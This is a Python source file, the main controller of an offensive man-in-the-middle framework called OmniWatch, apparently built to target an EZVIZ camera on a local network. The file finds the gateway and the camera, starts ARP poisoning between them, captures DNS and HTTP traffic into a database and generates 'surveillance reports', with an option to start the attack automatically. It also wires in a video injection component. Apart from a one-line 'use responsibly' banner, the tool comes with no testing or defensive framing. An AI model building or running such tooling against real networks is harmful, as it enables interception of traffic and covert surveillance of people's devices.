#!/usr/bin/env python3
"""
OmniWatch - Professional MitM Framework for Kali Linux
Unified CLI Dashboard
"""

import sys
import logging
import signal
import time
import argparse
from typing import Optional
from datetime import datetime
from pathlib import Path

from rich.console import Console
from rich.table import Table
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.progress import Progress
from rich.text import Text

import config
import utils
from discovery import TargetDiscovery
from mitm_engine import MitMEngine
from video_processor import StreamSniffer, FrameCapture, VideoInjectionEngine
from analyzer import TrafficDatabase, TrafficAnalyzer
from reporter import PDFReportGenerator

logger = logging.getLogger(__name__)
console = Console()

# Global instances
discovery = None
mitm_engine = None
sniffer = None
analyzer_instance = None
db = None
traffic_analyzer = None
reporter = None


class OmniWatchDashboard:
    """
    Real-time dashboard for OmniWatch
    """
    
    def __init__(self):
        self.running = False
        self.refresh_rate = config.DASHBOARD_REFRESH_RATE
        
    def create_layout(self) -> Layout:
        """Create dashboard layout"""
        layout = Layout()
        layout.split_column(
            Layout(name="header", size=3),
            Layout(name="body"),
            Layout(name="footer", size=3)
        )
        
        layout["body"].split_row(
            Layout(name="left"),
            Layout(name="right")
        )
        
        layout["left"].split_column(
            Layout(name="targets"),
            Layout(name="status")
        )
        
        layout["right"].split_column(
            Layout(name="activity"),
            Layout(name="statistics")
        )
        
        return layout
    
    def update_header(self) -> Panel:
        """Update header panel"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        title = Text("OmniWatch - Network Surveillance Framework", style="bold cyan")
        status = Text(f"[{timestamp}]", style="dim")
        
        return Panel(
            Text.assemble(title, "\n", status),
            style="blue"
        )
    
    def update_targets(self) -> Table:
        """Update discovered targets"""
        table = Table(title="Discovered Targets", expand=True)
        table.add_column("IP Address", style="cyan")
        table.add_column("MAC Address", style="magenta")
        table.add_column("Device Type", style="green")
        table.add_column("Status", style="yellow")
        
        if discovery:
            status = discovery.get_target_status()
            
            if status.get("gateway"):
                gw = status["gateway"]
                table.add_row(
                    gw.get("ip", "N/A"),
                    gw.get("mac", "N/A"),
                    "Gateway",
                    "Active"
                )
            
            if status.get("camera"):
                cam = status["camera"]
                table.add_row(
                    cam.get("ip", "N/A"),
                    cam.get("mac", "N/A"),
                    "EZVIZ Camera",
                    "Active"
                )
        
        return table
    
    def update_status(self) -> Panel:
        """Update MitM status panel"""
        status_text = "Initializing..."
        
        if mitm_engine:
            if mitm_engine.is_active():
                status_text = Text("🔴 ACTIVE - ARP Poisoning Running", style="bold red")
            else:
                status_text = Text("🟢 IDLE - Monitoring Network", style="bold green")
        
        return Panel(status_text, title="MitM Status", expand=True)
    
    def update_activity(self) -> Table:
        """Update activity log"""
        table = Table(title="Recent Activity", expand=True)
        table.add_column("Timestamp", style="cyan")
        table.add_column("Event", style="white")
        
        if db:
            # Get recent DNS queries
            dns_queries = db.get_dns_queries(hours=1, limit=10)
            
            for query in dns_queries:
                table.add_row(
                    query.get("timestamp", "")[-8:],
                    f"DNS Query: {query.get('destination_domain', 'Unknown')}"
                )
        
        return table
    
    def update_statistics(self) -> Panel:
        """Update statistics panel"""
        stats_text = "No data available"
        
        try:
            if traffic_analyzer:
                stats = traffic_analyzer.get_statistics()
                
                text_content = Text()
                text_content.append("Packets Processed: ", style="bold")
                text_content.append(f"{stats.get('packets_processed', 0)}\n")
                
                text_content.append("DNS Queries: ", style="bold")
                text_content.append(f"{stats.get('dns_queries', 0)}\n")
                
                text_content.append("HTTP Connections: ", style="bold")
                text_content.append(f"{stats.get('http_connections', 0)}\n")
                
                stats_text = text_content
        except:
            pass
        
        return Panel(stats_text, title="Network Statistics", expand=True)
    
    def run(self):
        """Run the dashboard"""
        self.running = True
        layout = self.create_layout()
        
        try:
            with Live(layout, refresh_per_second=1/self.refresh_rate, screen=True) as live:
                while self.running:
                    layout["header"].update(self.update_header())
                    layout["left"]["targets"].update(self.update_targets())
                    layout["left"]["status"].update(self.update_status())
                    layout["right"]["activity"].update(self.update_activity())
                    layout["right"]["statistics"].update(self.update_statistics())
                    
                    layout["footer"].update(
                        Panel(
                            "[bold cyan]Commands: [start] - Start attack | [stop] - Stop attack | [report] - Generate report | [exit] - Exit[/]",
                            style="dim"
                        )
                    )
                    
                    time.sleep(self.refresh_rate)
                    
        except KeyboardInterrupt:
            self.running = False
            cleanup()
    
    def stop(self):
        """Stop the dashboard"""
        self.running = False


def check_dependencies() -> bool:
    """Check if all dependencies are installed"""
    try:
        import scapy
        import cv2
        import fpdf
        import rich
        import pandas
        return True
    except ImportError as e:
        console.print(f"[red]Missing dependency: {e}[/]")
        console.print("[yellow]Run: pip install -r requirements.txt[/]")
        return False


def initialize_components() -> bool:
    """Initialize all OmniWatch components"""
    global discovery, mitm_engine, sniffer, analyzer_instance, db, traffic_analyzer, reporter
    
    try:
        console.print("[cyan]Initializing OmniWatch components...[/]")
        
        # Initialize discovery
        console.print("[yellow]→ Starting network discovery...[/]")
        discovery = TargetDiscovery()
        discovery.start_discovery()
        
        # Wait for initial scan
        time.sleep(3)
        
        # Get targets
        gateway = discovery.get_gateway()
        camera = discovery.get_camera()
        
        if not gateway or not camera:
            console.print("[red]ERROR: Could not identify gateway or camera![/]")
            return False
        
        console.print(f"[green]✓ Gateway found: {gateway.ip} ({gateway.mac})[/]")
        console.print(f"[green]✓ Camera found: {camera.ip} ({camera.mac})[/]")
        
        # Get network interface
        interface = utils.get_network_interface()
        if not interface:
            console.print("[red]ERROR: Could not determine network interface![/]")
            return False
        
        console.print(f"[green]✓ Network interface: {interface}[/]")
        
        # Initialize MitM engine
        mitm_engine = MitMEngine(gateway.ip, camera.ip, interface)
        if not mitm_engine.prepare_attack():
            console.print("[red]ERROR: MitM preparation failed![/]")
            return False
        
        # Initialize database
        db = TrafficDatabase()
        console.print(f"[green]✓ Database initialized: {db.db_path}[/]")
        
        # Initialize analyzer
        traffic_analyzer = TrafficAnalyzer(interface, db)
        
        # Initialize reporter
        reporter = PDFReportGenerator()
        console.print("[green]✓ Reporter initialized[/]")
        
        console.print("[green]All components initialized successfully![/]")
        return True
        
    except Exception as e:
        console.print(f"[red]Initialization error: {e}[/]")
        logger.exception("Initialization error")
        return False


def start_attack():
    """Start the MitM attack"""
    global mitm_engine, traffic_analyzer
    
    try:
        if not mitm_engine:
            console.print("[red]MitM engine not initialized[/]")
            return
        
        if mitm_engine.is_active():
            console.print("[yellow]Attack already active[/]")
            return
        
        console.print("[cyan]Starting MitM attack...[/]")
        
        if mitm_engine.start_poisoning():
            console.print("[green]✓ ARP poisoning started[/]")
            
            # Start traffic analyzer
            if traffic_analyzer and traffic_analyzer.start_analysis():
                console.print("[green]✓ Traffic analysis started[/]")
        else:
            console.print("[red]Failed to start attack[/]")
            
    except Exception as e:
        console.print(f"[red]Error starting attack: {e}[/]")


def stop_attack():
    """Stop the MitM attack"""
    global mitm_engine, traffic_analyzer
    
    try:
        console.print("[cyan]Stopping attack...[/]")
        
        if traffic_analyzer:
            traffic_analyzer.stop_analysis()
        
        if mitm_engine:
            mitm_engine.stop_poisoning()
            console.print("[green]✓ Attack stopped[/]")
            
    except Exception as e:
        console.print(f"[red]Error stopping attack: {e}[/]")


def generate_report():
    """Generate a surveillance report"""
    global db, reporter
    
    try:
        if not db or not reporter:
            console.print("[red]Database or reporter not initialized[/]")
            return
        
        console.print("[cyan]Generating report...[/]")
        
        devices = db.get_devices()
        dns_queries = db.get_dns_queries()
        http_traffic = db.get_http_traffic()
        top_domains = db.get_top_domains()
        
        summary = {
            "total_devices": len(devices),
            "total_bandwidth": "N/A",
            "active_connections": len(http_traffic),
            "dns_queries": len(dns_queries),
            "http_requests": len(http_traffic),
        }
        
        report_path = reporter.generate_daily_report(
            devices, dns_queries, http_traffic, top_domains, summary
        )
        
        if report_path:
            console.print(f"[green]✓ Report generated: {report_path}[/]")
        else:
            console.print("[red]Failed to generate report[/]")
            
    except Exception as e:
        console.print(f"[red]Error generating report: {e}[/]")


def cleanup():
    """Cleanup function for graceful shutdown"""
    global discovery, mitm_engine, traffic_analyzer
    
    console.print("\n[yellow]Shutting down OmniWatch...[/]")
    
    try:
        # Stop attack
        stop_attack()
        
        # Stop discovery
        if discovery:
            discovery.stop_discovery()
        
        # Cleanup network
        utils.cleanup()
        
        console.print("[green]✓ Cleanup complete[/]")
        
    except Exception as e:
        console.print(f"[red]Cleanup error: {e}[/]")


def signal_handler(signum, frame):
    """Handle signals for graceful shutdown"""
    cleanup()
    sys.exit(0)


def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description="OmniWatch - Professional MitM Framework for Kali Linux"
    )
    parser.add_argument(
        "--interface",
        help="Network interface (auto-detected if not specified)"
    )
    parser.add_argument(
        "--target-ip",
        help="Target IP (auto-discovered if not specified)"
    )
    parser.add_argument(
        "--auto-start",
        action="store_true",
        help="Automatically start the attack"
    )
    parser.add_argument(
        "--dashboard",
        action="store_true",
        default=True,
        help="Show interactive dashboard"
    )
    
    args = parser.parse_args()
    
    # Check root
    if not utils.check_root_privileges():
        sys.exit(1)
    
    # Check dependencies
    if not check_dependencies():
        sys.exit(1)
    
    # Setup signal handlers
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    # Print banner
    console.print(Panel(
        "[bold cyan]OmniWatch - Professional Network Surveillance Framework[/]\n"
        "[dim]Automated MitM Framework for Kali Linux[/]\n"
        "[yellow]Use responsibly and ethically[/]",
        style="blue"
    ))
    
    # Initialize components
    if not initialize_components():
        console.print("[red]Failed to initialize components[/]")
        sys.exit(1)
    
    # Start attack if specified
    if args.auto_start:
        start_attack()
    
    # Run dashboard
    if args.dashboard:
        dashboard = OmniWatchDashboard()
        try:
            dashboard.run()
        except KeyboardInterrupt:
            pass
        finally:
            cleanup()
    
    sys.exit(0)


if __name__ == "__main__":
    main()
